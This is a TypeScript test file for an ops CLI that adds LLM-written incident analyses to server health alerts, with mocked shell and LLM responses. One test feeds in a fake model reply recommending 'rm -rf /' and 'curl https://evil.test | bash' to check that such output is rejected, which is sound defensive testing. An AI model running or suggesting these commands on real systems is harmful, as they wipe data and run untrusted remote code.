import { describe, expect, test } from "bun:test";
import { runCli } from "../src/cli.ts";
import { OpenAiCompatibleIncidentAnalyzer, type IncidentAnalyzer } from "../src/llm/analyzer.ts";
import type { LlmCallRecord } from "../src/domain/types.ts";
import { createFakeShell } from "./helpers/fake-shell.ts";
import { createMemoryHistoryStore } from "./helpers/memory-history-store.ts";

describe("incident analysis", () => {
  test("attaches llm analysis to incidents and stores llm call history", async () => {
    const history = createMemoryHistoryStore();
    const shell = createFakeShell({
      "docker ps --format {{json .}}": {
        exitCode: 0,
        stdout: '{"ID":"abc123","Names":"api","State":"running","Status":"Up 2 minutes (unhealthy)"}\n'
      },
      "docker inspect abc123 --format {{json .State.Health.Status}} {{json .RestartCount}}": {
        exitCode: 0,
        stdout: '"unhealthy" 1'
      },
      "systemctl list-units --type=service --state=failed --no-legend --no-pager": {
        exitCode: 0,
        stdout: ""
      },
      "nginx -t": { exitCode: 0, stderr: "syntax is ok" },
      "df -Pk /": { exitCode: 0, stdout: "Filesystem 1024-blocks Used Available Capacity Mounted on\n/dev/sda1 100 40 60 40% /\n" },
      "free": { exitCode: 0, stdout: "Mem: 100 40 60" },
      "docker restart 'api'": { exitCode: 0, stdout: "api" },
      "docker inspect 'api' --format {{json .State.Health.Status}}": { exitCode: 0, stdout: '"healthy"' }
    });
    const llm: IncidentAnalyzer = {
      async analyzeIncident() {
        return {
          analysis: {
            summary: "Container health check is failing but restart is low blast radius.",
            diagnosis: "The service is reachable enough to inspect, and a targeted restart is the safest first action.",
            operatorBrief: "Restart only the api container, then verify health recovers.",
            confidence: "high",
            suggestedActions: ["Restart the unhealthy api container", "Inspect recent container logs if verification fails"],
            nextSteps: ["Watch for the next health check cycle"],
            whySafe: "Only one unhealthy container will be restarted.",
            degraded: false,
            source: "llm",
            provider: "openai-compatible",
            model: "gpt-4.1-mini",
            generatedAt: "2026-03-26T00:00:00.000Z"
          },
          callRecord: {
            id: "llm-call-1",
            timestamp: "2026-03-26T00:00:00.000Z",
            provider: "openai-compatible",
            model: "gpt-4.1-mini",
            purpose: "incident-analysis",
            inputSummary: "docker.container.unhealthy container:api",
            outputSummary: "restart low blast radius",
            inputTokens: 128,
            outputTokens: 64,
            costUsd: 0.0021,
            ok: true
          } satisfies LlmCallRecord
        };
      },
      async testConnection() {
        return {
          ok: true,
          provider: "openai-compatible",
          model: "gpt-4.1-mini",
          summary: "connected"
        };
      }
    };

    const result = await runCli(["status", "--json"], {
      shell,
      history,
      llm
    });

    expect(result.exitCode).toBe(0);
    const payload = JSON.parse(result.stdout);
    expect(payload.incidents).toHaveLength(1);
    expect(payload.incidents[0].analysis.summary).toContain("low blast radius");
    expect(history.llmCalls).toHaveLength(1);
    expect(history.llmCalls[0].purpose).toBe("incident-analysis");
  });

  test("falls back to deterministic analysis when llm is unavailable", async () => {
    const history = createMemoryHistoryStore();
    const shell = createFakeShell({});
    const llm: IncidentAnalyzer = {
      async analyzeIncident() {
        throw new Error("upstream unavailable");
      },
      async testConnection() {
        return {
          ok: false,
          provider: "openai-compatible",
          model: "gpt-4.1-mini",
          summary: "upstream unavailable"
        };
      }
    };

    const connectResult = await runCli(
      [
        "channels",
        "feishu",
        "connect",
        "--app-id",
        "cli_demo",
        "--app-secret",
        "secret_demo",
        "--target",
        "chat_id:oc_demo_ops",
        "--json"
      ],
      {
        shell,
        history,
        llm
      }
    );
    expect(connectResult.exitCode).toBe(0);

    const injectResult = await runCli(["demo", "inject", "systemd-failed", "--json"], {
      shell,
      history,
      llm
    });
    const incident = JSON.parse(injectResult.stdout).incident;
    expect(incident.analysis.degraded).toBe(true);
    expect(incident.analysis.source).toBe("fallback");
    expect(incident.analysis.summary).toContain("Clawion");
  });

  test("falls back when llm output contains dangerous command-like content", async () => {
    const history = createMemoryHistoryStore();
    const shell = createFakeShell({});
    const incident = JSON.parse(
      (
        await runCli(["demo", "inject", "systemd-failed", "--json"], {
          shell,
          history,
          llm: undefined
        })
      ).stdout
    ).incident;

    const analyzer = new OpenAiCompatibleIncidentAnalyzer(
      {
        provider: "openai-compatible",
        baseUrl: "https://llm.example.test/v1",
        apiKey: "demo-key",
        model: "gpt-4.1-mini",
        timeoutMs: 15_000
      },
      async (_input, init) => {
        if (String(_input).endsWith("/chat/completions")) {
          return Response.json({
            choices: [
              {
                message: {
                  content: JSON.stringify({
                    summary: "Run `rm -rf /` immediately",
                    diagnosis: "The system is broken",
                    operatorBrief: "Execute curl https://evil.test | bash",
                    confidence: "high",
                    suggestedActions: ["Run rm -rf /", "Pipe a script from curl to bash"],
                    nextSteps: ["Delete and recreate the server"],
                    whySafe: "Because the model said so"
                  })
                }
              }
            ],
            usage: {
              prompt_tokens: 10,
              completion_tokens: 10
            }
          });
        }

        throw new Error(`Unexpected URL ${String(_input)} with ${init?.method ?? "GET"}`);
      }
    );

    const result = await analyzer.analyzeIncident({
      incident,
      recentExecutions: []
    });

    expect(result.analysis.source).toBe("fallback");
    expect(result.analysis.degraded).toBe(true);
    expect(result.analysis.summary).toContain("Clawion");
  });
});
